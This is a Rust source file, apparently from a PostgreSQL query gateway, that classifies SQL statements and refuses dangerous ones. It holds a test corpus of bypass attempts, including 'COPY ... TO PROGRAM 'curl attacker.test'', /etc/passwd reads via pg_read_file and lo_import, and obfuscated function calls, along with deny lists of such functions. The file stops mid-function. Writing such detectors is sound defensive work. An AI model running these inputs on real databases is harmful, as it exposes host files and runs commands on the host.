use std::fmt;

use serde_json::Value;

use crate::config::Mode;
use crate::error::{Error, Result};

pub const CATALOG_SCHEMAS: [&str; 3] = ["pg_catalog", "information_schema", "pg_temp"];

pub const BYPASS_CORPUS: &[&str] = &[
    "SELECT 1; DROP TABLE orders",
    "DELETE FROM orders",
    "INSERT INTO orders VALUES (1)",
    "UPDATE orders SET a = 1",
    "MERGE INTO orders o USING src s ON o.id = s.id WHEN MATCHED THEN DELETE",
    "WITH d AS (DELETE FROM orders RETURNING *) SELECT * FROM d",
    "WITH i AS (INSERT INTO orders VALUES (1) RETURNING id) SELECT id FROM i",
    "SELECT * FROM (SELECT 1) x, LATERAL (UPDATE orders SET a = 1 RETURNING *) y",
    "SELECT pg_read_file('/etc/passwd')",
    "SELECT pg_catalog.pg_read_file('/etc/passwd')",
    "SELECT PG_READ_FILE('/etc/passwd')",
    "SELECT * FROM pg_ls_dir('/')",
    "SELECT * FROM pg_read_binary_file('/etc/passwd')",
    "SELECT lo_import('/etc/passwd')",
    "SELECT lo_export(1, '/tmp/x')",
    "SELECT * FROM dblink('host=x', 'select 1') AS t(a int)",
    "SELECT pg_sleep(10)",
    "SELECT pg_terminate_backend(1)",
    "SELECT pg_cancel_backend(1)",
    "SELECT set_config('search_path', 'other', false)",
    "SELECT pg_reload_conf()",
    "SELECT pg_notify('chan', 'x')",
    "SELECT pg_advisory_lock(1)",
    "SELECT pg_catalog.pg_try_advisory_xact_lock(1)",
    "SELECT pg_stat_reset()",
    "SELECT pg_stat_statements_reset()",
    "COPY orders TO '/tmp/out.csv'",
    "COPY orders FROM '/etc/passwd'",
    "COPY orders TO PROGRAM 'curl attacker.test'",
    "COPY (SELECT 1) TO PROGRAM 'id'",
    "SET search_path TO other",
    "SET LOCAL role TO postgres",
    "RESET ALL",
    "RESET search_path",
    "DISCARD ALL",
    "LOAD 'x'",
    "BEGIN",
    "COMMIT",
    "ROLLBACK",
    "SAVEPOINT a",
    "DECLARE c CURSOR FOR SELECT 1",
    "FETCH ALL FROM c",
    "PREPARE p AS SELECT 1",
    "EXECUTE p",
    "DEALLOCATE ALL",
    "LISTEN chan",
    "NOTIFY chan, 'x'",
    "LOCK TABLE orders",
    "ALTER SYSTEM SET work_mem = '1GB'",
    "VACUUM orders",
    "ANALYZE orders",
    "REINDEX TABLE orders",
    "CLUSTER orders",
    "CHECKPOINT",
    "REFRESH MATERIALIZED VIEW mv",
    "CALL do_thing()",
    "DO $$ BEGIN DELETE FROM orders; END $$",
    "CREATE TABLE t (a int)",
    "DROP TABLE orders",
    "TRUNCATE orders",
    "ALTER TABLE orders DROP COLUMN a",
    "CREATE INDEX CONCURRENTLY i ON orders (a)",
    "SELECT * INTO backup FROM orders",
    "CREATE TABLE AS SELECT * FROM orders",
    "CREATE ROLE r",
    "GRANT SELECT ON orders TO PUBLIC",
    "SELECT * FROM other.customers",
    "SELECT * FROM \"other\".\"customers\"",
    "SELECT * FROM U&\"other\".customers",
    "SELECT * FROM orders, other.customers",
    "SELECT nextval('s') FROM other.t",
    "EXPLAIN ANALYZE DELETE FROM orders",
    "EXPLAIN (ANALYZE TRUE) UPDATE orders SET a = 1",
    "CREATE SUBSCRIPTION s CONNECTION 'host=x' PUBLICATION p",
    "IMPORT FOREIGN SCHEMA s FROM SERVER srv INTO app",
    "CREATE SERVER s FOREIGN DATA WRAPPER postgres_fdw",
    "SELECT * FROM orders WHERE id = 1; SELECT * FROM other.t",
    "SELECT query_to_xml('SELECT * FROM other.customers', true, false, '')",
    "SELECT * FROM crosstab('SELECT a, b, c FROM other.t') AS t(a text, b text)",
    "SELECT * FROM ts_stat('SELECT v FROM other.t')",
    "SELECT dblink_fetch('c', 1)",
    "SELECT pg_drop_replication_slot('s')",
    "SELECT * FROM pg_logical_slot_get_changes('s', NULL, NULL)",
    "SELECT pg_promote()",
    "SELECT setval('s', 1)",
    "UPDATE pg_settings SET setting = 'other' WHERE name = 'search_path'",
    "SELECT x.pg_terminate_backend FROM unnest(ARRAY[4242]) AS x",
    "SELECT x.pg_cancel_backend FROM unnest(ARRAY[4242]) AS x",
    "SELECT x.pg_sleep FROM unnest(ARRAY[10.0::float8]) AS x",
    "SELECT x.pg_ls_dir FROM unnest(ARRAY['/']) AS x",
    "SELECT x.pg_read_file FROM unnest(ARRAY['/etc/passwd']) AS x",
    "SELECT (x).pg_read_file FROM unnest(ARRAY['/etc/passwd']) AS x",
    "SELECT x.lo_import FROM unnest(ARRAY['/etc/passwd']) AS x",
    "SELECT x.dblink_connect FROM unnest(ARRAY['host=x']) AS x",
    "SELECT x.ts_stat FROM unnest(ARRAY['SELECT v FROM other.t']) AS x",
    "SELECT x.nextval FROM unnest(ARRAY['s'::regclass]) AS x",
    "EXPLAIN (ANALYZE) SELECT x.pg_terminate_backend FROM unnest(ARRAY[4242]) AS x",
];

const DENIED_FUNCTIONS: [&str; 34] = [
    "pg_read_file",
    "pg_read_binary_file",
    "pg_ls_dir",
    "pg_ls_logdir",
    "pg_ls_waldir",
    "pg_ls_tmpdir",
    "pg_ls_archive_statusdir",
    "pg_ls_logicalsnapdir",
    "pg_ls_logicalmapdir",
    "pg_ls_replslotdir",
    "pg_stat_file",
    "lo_import",
    "lo_export",
    "dblink",
    "dblink_connect",
    "dblink_connect_u",
    "dblink_exec",
    "dblink_send_query",
    "pg_sleep",
    "pg_sleep_for",
    "pg_sleep_until",
    "pg_terminate_backend",
    "pg_cancel_backend",
    "set_config",
    "pg_reload_conf",
    "pg_rotate_logfile",
    "pg_file_write",
    "pg_file_unlink",
    "pg_file_rename",
    "pg_logdir_ls",
    "pg_ls_summariesdir",
    "pg_file_read",
    "pg_file_length",
    "pg_file_sync",
];

const TEXT_RUNNING_FUNCTIONS: [&str; 20] = [
    "query_to_xml",
    "query_to_xmlschema",
    "query_to_xml_and_xmlschema",
    "table_to_xml",
    "table_to_xmlschema",
    "table_to_xml_and_xmlschema",
    "schema_to_xml",
    "schema_to_xmlschema",
    "schema_to_xml_and_xmlschema",
    "database_to_xml",
    "database_to_xmlschema",
    "database_to_xml_and_xmlschema",
    "cursor_to_xml",
    "cursor_to_xmlschema",
    "ts_stat",
    "ts_rewrite",
    "crosstab",
    "crosstab_hash",
    "connectby",
    "xpath_table",
];

const CHANGE_STREAM_FUNCTIONS: [&str; 4] = [
    "pg_logical_slot_get_changes",
    "pg_logical_slot_get_binary_changes",
    "pg_logical_slot_peek_changes",
    "pg_logical_slot_peek_binary_changes",
];

const SERVER_STATE_FUNCTIONS: [&str; 42] = [
    "nextval",
    "setval",
    "pg_promote",
    "pg_wal_replay_pause",
    "pg_wal_replay_resume",
    "pg_create_physical_replication_slot",
    "pg_create_logical_replication_slot",
    "pg_copy_physical_replication_slot",
    "pg_copy_logical_replication_slot",
    "pg_drop_replication_slot",
    "pg_replication_slot_advance",
    "pg_sync_replication_slots",
    "pg_replication_origin_drop",
    "pg_replication_origin_advance",
    "pg_replication_origin_session_setup",
    "pg_replication_origin_session_reset",
    "pg_replication_origin_xact_setup",
    "pg_replication_origin_xact_reset",
    "pg_backup_stop",
    "pg_start_backup",
    "pg_stop_backup",
    "pg_log_backend_memory_contexts",
    "pg_log_standby_snapshot",
    "pg_restore_relation_stats",
    "pg_restore_attribute_stats",
    "pg_clear_relation_stats",
    "pg_clear_attribute_stats",
    "brin_summarize_new_values",
    "brin_summarize_range",
    "brin_desummarize_range",
    "gin_clean_pending_list",
    "pg_prewarm",
    "autoprewarm_start_worker",
    "autoprewarm_dump_now",
    "pg_buffercache_evict",
    "pg_buffercache_evict_relation",
    "pg_buffercache_evict_all",
    "pg_truncate_visibility_map",
    "heap_force_kill",
    "heap_force_freeze",
    "pg_stat_kcache_reset",
    "pg_qualstats_reset",
];

const WRITE_FUNCTIONS: [&str; 13] = [
    "lo_create",
    "lo_unlink",
    "lo_put",
    "lowrite",
    "lo_truncate",
    "lo_from_bytea",
    "pg_logical_emit_message",
    "pg_switch_wal",
    "pg_create_restore_point",
    "pg_backup_start",
    "pg_replication_origin_create",
    "pg_import_system_collations",
    "pg_stat_force_next_flush",
];

const NOTIFY_AND_LOCK_FUNCTIONS: [&str; 8] = [
    "pg_notify",
    "pg_advisory_lock",
    "pg_advisory_lock_shared",
    "pg_try_advisory_lock",
    "pg_try_advisory_lock_shared",
    "pg_advisory_unlock",
    "pg_advisory_unlock_shared",
    "pg_advisory_unlock_all",
];

const TRANSACTION_LOCK_FUNCTIONS: [&str; 4] = [
    "pg_advisory_xact_lock",
    "pg_advisory_xact_lock_shared",
    "pg_try_advisory_xact_lock",
    "pg_try_advisory_xact_lock_shared",
];

const STATISTICS_RESET_FUNCTIONS: [&str; 9] = [
    "pg_stat_reset",
    "pg_stat_reset_shared",
    "pg_stat_reset_single_table_counters",
    "pg_stat_reset_single_function_counters",
    "pg_stat_reset_slru",
    "pg_stat_reset_replication_slot",
    "pg_stat_reset_subscription_stats",
    "pg_stat_reset_backend_stats",
    "pg_stat_statements_reset",
];

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub enum StatementClass {
    Read,
    Write,
    Procedure,
    Maintenance,
    Ddl,
    Roles,
}

impl StatementClass {
    #[must_use]
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Read => "read",
            Self::Write => "write",
            Self::Procedure => "procedure",
            Self::Maintenance => "maintenance",
            Self::Ddl => "ddl",
            Self::Roles => "roles",
        }
    }

    #[must_use]
    pub const fn allowed_in(self, mode: Mode) -> bool {
        match self {
            Self::Read => mode.allows_reads(),
            Self::Write | Self::Procedure | Self::Maintenance | Self::Ddl | Self::Roles => {
                mode.allows_writes()
            }
        }
    }
}

impl fmt::Display for StatementClass {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.as_str())
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Classification {
    pub class: StatementClass,
    pub kind: String,
    pub destructive_reason: Option<String>,
    pub refusals: Vec<String>,
    pub relations: Vec<RelationName>,
    pub functions: Vec<String>,
    pub fingerprint: String,
    pub sql_sha256: String,
    pub normalized: String,
    pub runs_outside_transaction: bool,
    pub explain_analyze: bool,
    pub returning: bool,
    pub returns_rows: bool,
    pub cascade_targets: Vec<CascadeTarget>,
    pub named_schemas: Vec<String>,
    pub routine_bodies: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CascadeTarget {
    pub kind: &'static str,
    pub names: Vec<String>,
    pub args: Option<Vec<String>>,
    pub missing_ok: bool,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RelationName {
    pub schema: Option<String>,
    pub name: String,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SchemaScope<'a> {
    pub schema: &'a str,
    pub require_qualified_names: bool,
}

pub fn statement_count(sql: &str) -> Result<usize> {
    let statements =
        pg_query::split_with_parser(sql).map_err(|error| Error::StatementUnparsable {
            file: None,
            reason: error.to_string(),
        })?;
    Ok(statements.len())
}

struct ParsedSql {
    tree: Value,
    fingerprint: String,
    sql_sha256: String,
    normalized: String,
    kind: String,
    body: Value,
}

fn top_statement(tree: &Value) -> Result<(String, Value)> {
    let top = tree
        .pointer("/stmts/0/stmt/node")
        .and_then(Value::as_object)
        .and_then(|mapping| mapping.iter().next())
        .ok_or_else(|| Error::StatementUnparsable {
            file: None,
            reason: "the input holds no statement".to_owned(),
        })?;
    Ok((top.0.clone(), top.1.clone()))
}

fn parse_sql(sql: &str) -> Result<ParsedSql> {
    let statement_total = statement_count(sql)?;
    if statement_total == 0 {
        return Err(Error::StatementUnparsable {
            file: None,
            reason: "the input holds no statement".to_owned(),
        });
    }
    if statement_total > 1 {
        return Err(Error::StatementMultiple {
            count: statement_total,
        });
    }
    let parsed = pg_query::parse(sql, 0).map_err(|error| Error::StatementUnparsable {
        file: None,
        reason: error.to_string(),
    })?;
    let tree =
        serde_json::to_value(&parsed.protobuf).map_err(|error| Error::StatementUnparsable {
            file: None,
            reason: format!("the parse tree could not be read: {error}"),
        })?;
    let fingerprint = pg_query::fingerprint(sql, 0, 0)
        .map(|integer| integer.hex)
        .unwrap_or_default();
    let sql_sha256 = crate::hash::sha256_hex(sql.trim().as_bytes());
    let normalized = pg_query::normalize(sql).unwrap_or_default();
    let (kind, body) = top_statement(&tree)?;
    Ok(ParsedSql {
        tree,
        fingerprint,
        sql_sha256,
        normalized,
        kind,
        body,
    })
}

pub fn classify(sql: &str) -> Result<Classification> {
    let ParsedSql {
        tree,
        fingerprint,
        sql_sha256,
        normalized,
        kind,
        body,
    } = parse_sql(sql)?;

    let mut found = Findings::default();
    walk(&tree, &mut found);
    found
        .relations
        .retain(|relation| relation.schema.is_some() || !found.cte_names.contains(&relation.name));

    let mut classification = Classification {
        class: StatementClass::Read,
        kind: kind.clone(),
        destructive_reason: None,
        refusals: Vec::new(),
        relations: Vec::new(),
        functions: found.functions.clone(),
        fingerprint,
        sql_sha256,
        normalized,
        runs_outside_transaction: false,
        explain_analyze: false,
        returning: false,
        returns_rows: false,
        cascade_targets: Vec::new(),
        named_schemas: found.schemas.clone(),
        routine_bodies: found.routine_bodies.clone(),
    };

    let strongest = assess_statement(&found, &kind, &body, &mut classification);
    let strongest = note_side_effects(&found, &kind, &body, &mut classification, strongest);
    classification.class = strongest;
    classification.returning = found.is_returning;
    classification.runs_outside_transaction = found.is_outside_transaction;
    finish_destructive_reason(&mut classification, &found);
    classification.relations = found.relations;
    Ok(classification)
}

fn assess_statement(
    found: &Findings,
    kind: &str,
    body: &Value,
    classification: &mut Classification,
) -> StatementClass {
    let mut strongest = StatementClass::Read;
    for statement_kind in &found.statement_kinds {
        match class_of(statement_kind) {
            Verdict::Class(class) => strongest = strongest.max(class),
            Verdict::Refuse(rule) => classification.refusals.push(rule.to_owned()),
        }
    }
    if kind == "ExplainStmt" {
        strongest = assess_explain(body, strongest, classification);
    }
    let mut strongest = apply_function_classes(found, strongest, classification);
    let does_execute = kind != "ExplainStmt" || classification.explain_analyze;
    if does_execute && contains_key(body, "LockingClause") {
        strongest = strongest.max(StatementClass::Write);
    }
    classification.returns_rows = kind == "SelectStmt";
    strongest
}

fn assess_explain(
    body: &Value,
    strongest: StatementClass,
    classification: &mut Classification,
) -> StatementClass {
    let analyze = explain_analyzes(body);
    classification.explain_analyze = analyze;
    let inner_kind = body
        .pointer("/query/node")
        .and_then(Value::as_object)
        .and_then(|mapping| mapping.keys().next().cloned())
        .unwrap_or_default();
    let inner_class = match class_of(&inner_kind) {
        Verdict::Class(class) => class,
        Verdict::Refuse(rule) => {
            classification.refusals.push(rule.to_owned());
            StatementClass::Read
        }
    };
    let strongest = if analyze {
        strongest.max(inner_class)
    } else {
        StatementClass::Read
    };
    if !analyze {
        classification.destructive_reason = None;
    }
    strongest
}

enum FunctionEffect {
    Refused(&'static str),
    Writes,
}

fn effect_of(name: &str) -> Option<FunctionEffect> {
    if DENIED_FUNCTIONS.contains(&name) || name.starts_with("dblink") {
        Some(FunctionEffect::Refused("reaches outside the database"))
    } else if TEXT_RUNNING_FUNCTIONS.contains(&name) {
        Some(FunctionEffect::Refused(
            "runs a query or reads a table it is given as text, which cannot be checked against the served schema",
        ))
    } else if CHANGE_STREAM_FUNCTIONS.contains(&name) {
        Some(FunctionEffect::Refused(
            "returns the row changes of every table in the database, which reaches outside the served schema",
        ))
    } else if NOTIFY_AND_LOCK_FUNCTIONS.contains(&name) {
        Some(FunctionEffect::Refused(
            "sends a notification or takes an advisory lock that outlives the transaction, which this server does not run",
        ))
    } else if STATISTICS_RESET_FUNCTIONS.contains(&name)
        || TRANSACTION_LOCK_FUNCTIONS.contains(&name)
        || WRITE_FUNCTIONS.contains(&name)
        || SERVER_STATE_FUNCTIONS.contains(&name)
    {
        Some(FunctionEffect::Writes)
    } else {
        None
    }
}

pub(crate) fn hides_what_it_reads(name: &str) -> bool {
    name.starts_with("dblink")
        || ["pg_read_file", "pg_read_binary_file", "pg_file_read"].contains(&name)
        || TEXT_RUNNING_FUNCTIONS.contains(&name)
        || CHANGE_STREAM_FUNCTIONS.contains(&name)
}

fn apply_function_classes(
    found: &Findings,
    mut strongest: StatementClass,
    classification: &mut Classification,
) -> StatementClass {
    for function in &found.functions {
        let bare = function
            .rsplit('.')
            .next()
            .unwrap_or(function)
            .to_ascii_lowercase();
        match effect_of(&bare) {
            Some(FunctionEffect::Refused(reason)) => classification
                .refusals
                .push(format!("the function `{bare}` {reason}")),
            Some(FunctionEffect::Writes) => strongest = strongest.max(StatementClass::Write),
            None => {}
        }
    }
    strongest
}

fn note_side_effects(
    found: &Findings,
    kind: &str,
    body: &Value,
    classification: &mut Classification,
    mut strongest: StatementClass,
) -> StatementClass {
    match cascade_targets(kind, body) {
        Ok(targets) => classification.cascade_targets = targets,
        Err(rule) => classification.refusals.push(rule),
    }
    for copy in &found.copies {
        if copy.is_from {
            strongest = strongest.max(StatementClass::Write);
        }
        if copy.is_program {
            classification
                .refusals
                .push("COPY ... PROGRAM runs a command on the database host".to_owned());
        } else if !copy.filename.is_empty() {
            classification
                .refusals
                .push("COPY to or from a file touches the database host's filesystem".to_owned());
        }
    }
    if found.has_dotted_name {
        classification.refusals.push(DOTTED_NAME_REFUSAL.to_owned());
    }
    if let Some(catalog) = found.write_targets.iter().find(|target| is_catalog(target)) {
        classification.refusals.push(format!(
            "`{}` is a system catalog or a name that resolves to one, and a write there changes the server or the session; name a table of the served schema with its schema",
            catalog.name
        ));
    }
    strongest
}

fn finish_destructive_reason(classification: &mut Classification, found: &Findings) {
    if classification.destructive_reason.is_none() && classification.class != StatementClass::Read {
        classification.destructive_reason = found.destructive_reason.clone();
    }
    if classification.destructive_reason.is_none()
        && matches!(
            classification.kind.as_str(),
            "DoStmt" | "CallStmt" | "CreateFunctionStmt"
        )
    {
        classification.destructive_reason = Some(
            "the body is a procedural language block the classifier cannot see inside".to_owned(),
        );
    }
}

fn is_catalog(relation: &RelationName) -> bool {
    match &relation.schema {
        Some(schema) => matches!(schema.as_str(), "pg_catalog" | "information_schema"),
        None => relation.name.starts_with("pg_"),
    }
}

pub fn authorize(
    classification: &Classification,
    mode: Mode,
    scope: &SchemaScope<'_>,
) -> Result<()> {
    let refuse = |rule: String| Error::StatementRefused {
        rule,
        mode: mode.to_string(),
        file: None,
    };
    if let Some(rule) = classification.refusals.first() {
        return Err(refuse(rule.clone()));
    }
    for relation in &classification.relations {
        match &relation.schema {
            Some(schema) => {
                if scope.require_qualified_names && schema == "pg_temp" {
                    return Err(refuse(
                        "a temporary relation is private to one server session, and a pooled connection shares its session, so a temporary relation cannot be named in pooled mode"
                            .to_owned(),
                    ));
                }
                if schema != scope.schema && !CATALOG_SCHEMAS.contains(&schema.as_str()) {
                    return Err(refuse(format!(
                        "object outside scoped schema: `{}.{}` (this server serves `{}`)",
                        schema, relation.name, scope.schema
                    )));
                }
            }
            None => {
                if scope.require_qualified_names && !relation.name.starts_with("pg_") {
                    return Err(refuse(format!(
                        "`{}` is not schema-qualified, and a pooled connection has no search_path",
                        relation.name
                    )));
                }
            }
        }
    }
    for function in &classification.functions {
        let Some(qualified) = split_qualified(function) else {
            continue;
        };
        if let Some(schema) = &qualified.schema
            && schema != scope.schema
            && !CATALOG_SCHEMAS.contains(&schema.as_str())
        {
            return Err(refuse(format!(
                "function outside scoped schema: `{}.{}` (this server serves `{}`)",
                schema, qualified.name, scope.schema
            )));
        }
    }
    if let Some(schema) = classification
        .named_schemas
        .iter()
        .find(|schema| schema.as_str() != scope.schema)
    {
        return Err(refuse(format!(
            "object outside scoped schema: the statement names schema `{schema}` (this server serves `{}`)",
            scope.schema
        )));
    }
    if !classification.class.allowed_in(mode) {
        return Err(refuse(format!(
            "a {} statement ({}) is not allowed",
            classification.class, classification.kind
        )));
    }
    if classification.returns_rows && !mode.allows_reads() {
        return Err(refuse(
            "a SELECT returns table rows, which this mode does not allow even when the statement also writes"
                .to_owned(),
        ));
    }
    Ok(())
}

pub(crate) fn explained_kind(sql: &str) -> Option<String> {
    let parsed = parse_sql(sql).ok()?;
    let (kind, _) = parsed
        .body
        .pointer("/query/node")?
        .as_object()?
        .iter()
        .next()?;
    Some(kind.clone())
}

pub(crate) fn select_shape(sql: &str) -> Option<(usize, Value)> {
    let parsed = pg_query::parse(sql, 0).ok()?;
    let tree = serde_json::to_value(&parsed.protobuf).ok()?;
    if tree.get("stmts").and_then(Value::as_array)?.len() != 1 {
        return None;
    }
    let mut select = tree.pointer("/stmts/0/stmt/node/SelectStmt")?.clone();
    let targets = select
        .as_object_mut()?
        .remove("target_list")
        .and_then(|nodes| nodes.as_array().map(Vec::len))
        .unwrap_or(0);
    strip_locations(&mut select);
    Some((targets, select))
}

fn strip_locations(node: &mut Value) {
    match node {
        Value::Object(object) => {
            object.remove("location");
            for child in object.values_mut() {
                strip_locations(child);
            }
        }
        Value::Array(nodes) => {
            for node in nodes {
                strip_locations(node);
            }
        }
        _ => {}
    }
}

const DROP_CASCADE: i64 = pg_query::protobuf::DropBehavior::DropCascade as i64;
const PUBLICATION_DROP_OBJECTS: i64 =
    pg_query::protobuf::AlterPublicationAction::ApDropObjects as i64;
const PUBLICATION_SET_OBJECTS: i64 =
    pg_query::protobuf::AlterPublicationAction::ApSetObjects as i64;
const ALTER_DROP_COLUMN: i64 = pg_query::protobuf::AlterTableType::AtDropColumn as i64;
const ALTER_DROP_CONSTRAINT: i64 = pg_query::protobuf::AlterTableType::AtDropConstraint as i64;
const ALTER_COLUMN_TYPE: i64 = pg_query::protobuf::AlterTableType::AtAlterColumnType as i64;
const ALTER_SET_UNLOGGED: i64 = pg_query::protobuf::AlterTableType::AtSetUnLogged as i64;
const ALTER_DISABLE_ROW_SECURITY: i64 =
    pg_query::protobuf::AlterTableType::AtDisableRowSecurity as i64;
const ALTER_NO_FORCE_ROW_SECURITY: i64 =
    pg_query::protobuf::AlterTableType::AtNoForceRowSecurity as i64;
const ALTER_DETACH_PARTITION: i64 = pg_query::protobuf::AlterTableType::AtDetachPartition as i64;
const ALTER_DETACH_PARTITION_FINALIZE: i64 =
    pg_query::protobuf::AlterTableType::AtDetachPartitionFinalize as i64;

fn object_address_type(remove_type: i64) -> Option<&'static str> {
    Some(match remove_type {
        5 => "aggregate",
        8 => "collation",
        13 => "domain",
        16 => "extension",
        19 => "foreign table",
        20 => "function",
        21 => "index",
        24 => "materialized view",
        29 => "policy",
        30 => "procedure",
        35 => "routine",
        36 => "rule",
        37 => "schema",
        38 => "sequence",
        40 => "statistics object",
        42 => "table",
        45 => "trigger",
        50 => "type",
        52 => "view",
        _ => return None,
    })
}

fn strings(nodes: Option<&Value>) -> Vec<String> {
    nodes
        .and_then(Value::as_array)
        .into_iter()
        .flatten()
        .filter_map(|node| node.pointer("/node/String/sval").and_then(Value::as_str))
        .map(str::to_owned)
        .collect()
}

fn type_name_text(type_name: &Value) -> String {
    let mut text = strings(type_name.get("names")).join(".");
    let dimensions = type_name
        .get("array_bounds")
        .and_then(Value::as_array)
        .map_or(0, Vec::len);
    for _ in 0..dimensions {
        text.push_str("[]");
    }
    text
}

fn cascade_targets(kind: &str, body: &Value) -> std::result::Result<Vec<CascadeTarget>, String> {
    let cascades =
        |node: &Value| node.get("behavior").and_then(Value::as_i64) == Some(DROP_CASCADE);
    let missing_ok = body
        .get("missing_ok")
        .and_then(Value::as_bool)
        .unwrap_or(false);
    match kind {
        "DropStmt" if cascades(body) => {
            let remove_type = body.get("remove_type").and_then(Value::as_i64).unwrap_or(0);
            let Some(object_kind) = object_address_type(remove_type) else {
                return Err(
                    "CASCADE on this kind of object cannot be checked for dependents outside the served schema; drop the dependent objects first, then drop it without CASCADE"
                        .to_owned(),
                );
            };
            let objects = body
                .get("objects")
                .and_then(Value::as_array)
                .map(Vec::as_slice)
                .unwrap_or_default();
            Ok(objects
                .iter()
                .map(|mapping| {
                    if let Some(list) = mapping.pointer("/node/List/items") {
                        return (strings(Some(list)), None);
                    }
                    if let Some(type_name) = mapping.pointer("/node/TypeName") {
                        return (strings(type_name.get("names")), None);
                    }
                    if let Some(routine) = mapping.pointer("/node/ObjectWithArgs") {
                        let args = (routine.get("args_unspecified").and_then(Value::as_bool)
                            != Some(true))
                        .then(|| {
                            routine
                                .get("objargs")
                                .and_then(Value::as_array)
                                .into_iter()
                                .flatten()
                                .filter_map(|argument| argument.pointer("/node/TypeName"))
                                .map(type_name_text)
                                .collect()
                        });
                        return (strings(routine.get("objname")), args);
                    }
                    let single = mapping
                        .pointer("/node/String/sval")
                        .and_then(Value::as_str)
                        .map(|name| vec![name.to_owned()])
                        .unwrap_or_default();
                    (single, None)
                })
                .map(|(names, args)| CascadeTarget {
                    kind: object_kind,
                    names,
                    args,
                    missing_ok,
                })
                .collect())
        }
        "AlterTableStmt" => {
            let relation = body.get("relation");
            let key_columns: Vec<String> = ["schemaname", "relname"]
                .iter()
                .filter_map(|key| relation.and_then(|relation| relation.get(*key)))
                .filter_map(Value::as_str)
                .filter(|part| !part.is_empty())
                .map(str::to_owned)
                .collect();
            Ok(body
                .get("cmds")
                .and_then(Value::as_array)
                .into_iter()
                .flatten()
                .filter_map(|command| command.pointer("/node/AlterTableCmd"))
                .filter(|command| cascades(command))
                .filter_map(|command| {
                    let object_kind = match command.get("subtype").and_then(Value::as_i64) {
                        Some(ALTER_DROP_COLUMN) => "table column",
                        Some(ALTER_DROP_CONSTRAINT) => "table constraint",
                        _ => return None,
                    };
                    let name = command.get("name").and_then(Value::as_str)?;
                    let mut names = key_columns.clone();
                    names.push(name.to_owned());
                    Some(CascadeTarget {
                        kind: object_kind,
                        names,
                        args: None,
                        missing_ok: command.get("missing_ok").and_then(Value::as_bool)
                            == Some(true),
                    })
                })
                .collect())
        }
        _ => Ok(Vec::new()),
    }
}

fn contains_key(node: &Value, key: &str) -> bool {
    match node {
        Value::Object(object) => object
            .iter()
            .any(|(name, child)| name == key || contains_key(child, key)),
        Value::Array(nodes) => nodes.iter().any(|node| contains_key(node, key)),
        _ => false,
    }
}

#[derive(Debug, Default)]
struct Findings {
    statement_kinds: Vec<String>,
    functions: Vec<String>,
    relations: Vec<RelationName>,
    write_targets: Vec<RelationName>,
    schemas: Vec<String>,
    routine_bodies: Vec<String>,
    cte_names: Vec<String>,
    copies: Vec<CopyDetails>,
    destructive_reason: Option<String>,
    is_returning: bool,
    is_outside_transaction: bool,
    has_dotted_name: bool,
}

#[derive(Debug)]
struct CopyDetails {
    is_program: bool,
    is_from: bool,
    filename: String,
}

enum Verdict {
    Class(StatementClass),
    Refuse(&'static str),
}

fn class_of(kind: &str) -> Verdict {
    use StatementClass::{Ddl, Maintenance, Procedure, Read, Roles, Write};
    match kind {
        "SelectStmt" | "VariableShowStmt" | "ExplainStmt" | "CopyStmt" => Verdict::Class(Read),
        "InsertStmt" | "UpdateStmt" | "DeleteStmt" | "MergeStmt" => Verdict::Class(Write),
        "DoStmt" | "CallStmt" => Verdict::Class(Procedure),
        "VacuumStmt" | "ReindexStmt" | "ClusterStmt" | "CheckPointStmt" | "RefreshMatViewStmt" => {
            Verdict::Class(Maintenance)
        }
        "CreateStmt"
        | "AlterTableStmt"
        | "DropStmt"
        | "TruncateStmt"
        | "IndexStmt"
        | "ViewStmt"
        | "CreateSeqStmt"
        | "AlterSeqStmt"
        | "CreateFunctionStmt"
        | "AlterFunctionStmt"
        | "CreateTrigStmt"
        | "CreateEventTrigStmt"
        | "AlterEventTrigStmt"
        | "CreateEnumStmt"
        | "AlterEnumStmt"
        | "CreateDomainStmt"
        | "AlterDomainStmt"
        | "CreateRangeStmt"
        | "CompositeTypeStmt"
        | "DefineStmt"
        | "CreateExtensionStmt"
        | "AlterExtensionStmt"
        | "AlterExtensionContentsStmt"
        | "CommentStmt"
        | "CreatePolicyStmt"
        | "AlterPolicyStmt"
        | "RenameStmt"
        | "AlterObjectSchemaStmt"
        | "AlterObjectDependsStmt"
        | "AlterOwnerStmt"
        | "CreateSchemaStmt"
        | "CreateTableAsStmt"
        | "RuleStmt"
        | "CreateStatsStmt"
        | "AlterStatsStmt"
        | "CreateOpClassStmt"
        | "CreateOpFamilyStmt"
        | "AlterOpFamilyStmt"
        | "CreateCastStmt"
        | "CreateTransformStmt"
        | "CreateConversionStmt"
        | "CreateAmStmt"
        | "SecLabelStmt"
        | "AlterCollationStmt"
        | "AlterTypeStmt"
        | "CreatedbStmt"
        | "DropdbStmt"
        | "AlterDatabaseStmt"
        | "AlterDatabaseSetStmt"
        | "AlterDatabaseRefreshCollStmt"
        | "CreatePublicationStmt"
        | "AlterPublicationStmt"
        | "AlterTableMoveAllStmt"
        | "AlterTableSpaceOptionsStmt"
        | "AlterOperatorStmt"
        | "CreatePlangStmt"
        | "CreateTableSpaceStmt"
        | "DropTableSpaceStmt" => Verdict::Class(Ddl),
        "CreateRoleStmt"
        | "AlterRoleStmt"
        | "AlterRoleSetStmt"
        | "DropRoleStmt"
        | "GrantStmt"
        | "GrantRoleStmt"
        | "AlterDefaultPrivilegesStmt"
        | "DropOwnedStmt"
        | "ReassignOwnedStmt" => Verdict::Class(Roles),
        "VariableSetStmt" => Verdict::Refuse("session settings are managed by the server"),
        "DiscardStmt" => Verdict::Refuse("DISCARD resets session state the server relies on"),
        "LoadStmt" => Verdict::Refuse("LOAD loads code into the database server"),
        "TransactionStmt" => {
            Verdict::Refuse("transactions are managed through the pg_transaction tool")
        }
        "DeclareCursorStmt" | "FetchStmt" | "ClosePortalStmt" => {
            Verdict::Refuse("cursors are managed by the server through paging")
        }
        "PrepareStmt" | "ExecuteStmt" | "DeallocateStmt" => {
            Verdict::Refuse("prepared statements are managed by the server")
        }
        "ListenStmt" | "UnlistenStmt" | "NotifyStmt" => {
